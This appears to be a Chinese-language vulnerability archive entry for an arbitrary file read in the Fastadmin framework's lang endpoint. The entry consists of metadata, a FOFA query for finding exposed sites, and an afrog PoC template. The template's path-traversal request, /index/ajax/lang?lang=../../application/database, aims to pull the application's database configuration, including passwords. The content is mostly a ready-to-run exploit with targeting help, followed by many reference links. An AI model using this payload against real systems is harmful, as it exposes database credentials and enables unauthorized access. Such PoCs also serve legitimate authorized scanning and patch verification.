---
title: 'fastadmin-lang-fileread: Fastadmin 框架 lang 接口任意文件读取'
cve: ''
severity: 高危
type: ''
vendor: fastadmin
product: Fastadmin
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/fastadmin-lang-fileread.yaml
biupoc_url: https://poc.biu.life/ti/dgpzA0wxPz_miv5qCcVxi7Lx-RPJjGsIX4kBYF9d95zz3XGmeO0pcbveCOhepGlf5WRr0K5-_d_q6MEjGv7Z8cBwcrHKUf-3hKYX0YZMA8-Bpsu0pJPL08Q
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/Fastadmin/Fastadmin%E6%A1%86%E6%9E%B6%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://comate.baidu.com/zh/page/ax4qkjt9jkp
- https://blog.csdn.net/WuYSec/article/details/139766056
- https://zhuanlan.zhihu.com/p/1929329666063341563
- https://wiki.shikangsi.com/post/share/da0292b8-0f92-4e6e-bdb7-73f47b901acd
- https://github.com/ahisec/nuclei-tps/blob/main/http/vulnerabilities/fastadmin/fastadmin-framework-lfi.yaml
- https://cloud.tencent.com/developer/article/2476981
- https://ask.fastadmin.net/question/46696.html
- http://blog.mryxh.cn/3963.html
- https://learnku.com/articles/88906
- https://www.secevery.com/toBugInfo?id=1802906372069826562
- https://blog.csdn.net/qq_41904294/article/details/139737287
- https://cn-sec.com/archives/3228833.html
- http://m.blog.itpub.net/70041598/viewspace-3051495/
- https://ask.fastadmin.net/question/46043.html
- https://cloud.tencent.com/developer/article/2432376
- https://comate.baidu.com/zh/page/c4pqq75x1lj
- https://github.com/projectdiscovery/nuclei-templates/issues/10077
- https://cn-sec.com/archives/2869544.html
---

# fastadmin-lang-fileread: Fastadmin 框架 lang 接口任意文件读取

> 数据来源：[BiuPoC](https://poc.biu.life/ti/dgpzA0wxPz_miv5qCcVxi7Lx-RPJjGsIX4kBYF9d95zz3XGmeO0pcbveCOhepGlf5WRr0K5-_d_q6MEjGv7Z8cBwcrHKUf-3hKYX0YZMA8-Bpsu0pJPL08Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Fastadmin
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: app="FASTADMIN-框架"

## PoC

```yaml
id: fastadmin-lang-fileread

info:
  name: Fastadmin 框架 lang 接口任意文件读取
  author: zan8in
  severity: high
  verified: true
  description: |-
    fofa: app="FASTADMIN-框架"
  tags: fastadmin,fileread
  created: 2024/06/17

rules:
  r0:
    request:
      method: GET
      path: /index/ajax/lang?lang=../../application/database
    expression: |
      response.status == 200 && 
      (response.body.bcontains(b'jsonpReturn') || response.body.bcontains(b'define({')) && 
      response.body.bcontains(b'"database"') && 
      response.body.bcontains(b'"password"')
expression: r0()
```

独立文件：[`pocs/2025/2025_fastadmin-lang-fileread-fastadmin-框架-lang-接口任意文件读取.yaml`](../../pocs/2025/2025_fastadmin-lang-fileread-fastadmin-框架-lang-接口任意文件读取.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/fastadmin-lang-fileread.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/Fastadmin/Fastadmin%E6%A1%86%E6%9E%B6%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://comate.baidu.com/zh/page/ax4qkjt9jkp
- https://blog.csdn.net/WuYSec/article/details/139766056
- https://zhuanlan.zhihu.com/p/1929329666063341563
- https://wiki.shikangsi.com/post/share/da0292b8-0f92-4e6e-bdb7-73f47b901acd
- https://github.com/ahisec/nuclei-tps/blob/main/http/vulnerabilities/fastadmin/fastadmin-framework-lfi.yaml
- https://cloud.tencent.com/developer/article/2476981
- https://ask.fastadmin.net/question/46696.html
- http://blog.mryxh.cn/3963.html
- https://learnku.com/articles/88906
- https://www.secevery.com/toBugInfo?id=1802906372069826562
- https://blog.csdn.net/qq_41904294/article/details/139737287
- https://cn-sec.com/archives/3228833.html
- http://m.blog.itpub.net/70041598/viewspace-3051495/
- https://ask.fastadmin.net/question/46043.html
- https://cloud.tencent.com/developer/article/2432376
- https://comate.baidu.com/zh/page/c4pqq75x1lj
- https://github.com/projectdiscovery/nuclei-templates/issues/10077
- https://cn-sec.com/archives/2869544.html
